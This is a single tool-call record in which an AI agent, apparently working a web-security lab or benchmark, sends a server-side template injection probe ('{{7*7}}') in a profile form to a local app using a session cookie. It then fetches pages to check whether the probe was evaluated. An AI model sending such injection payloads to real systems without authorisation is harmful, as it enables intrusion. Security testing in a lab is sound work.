# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"C='session=eyJ1c2VyX2lkIjoxfQ.aw46kw.TU9a2N1LyWBODcM_IBJdw-bqvy4'\nB='http://127.0.0.1:32932'\necho '--- POST /profile with SSTI payloads ---'\ncurl -s -i -X POST \"$B/profile\" -H \"Cookie: $C\" \\\n --data-urlencode 'name={{7*7}}' --data-urlencode 'lastname=Doe' --data-urlencode 'email=john@example.com' \\\n --data-urlencode 'loan_amount=10000.0' --data-urlencode 'loan_term_months=60' --data-urlencode 'monthly_payment=212.47' -o /tmp/p1.txt -w 'code=%{http_code} size=%{size_download}\\n'\nhead -20 /tmp/p1.txt\necho '--- GET /home after ---'\ncurl -s \"$B/home\" -H \"Cookie: $C\" | grep -i -o 'Welcome[^\u003c]*'\necho '--- GET /profile after ---'\ncurl -s \"$B/profile\" -H \"Cookie: $C\" | grep -o 'value=\"[^\"]*\"'","timeout":30},"identifier":"test_profile_ssti"}
```

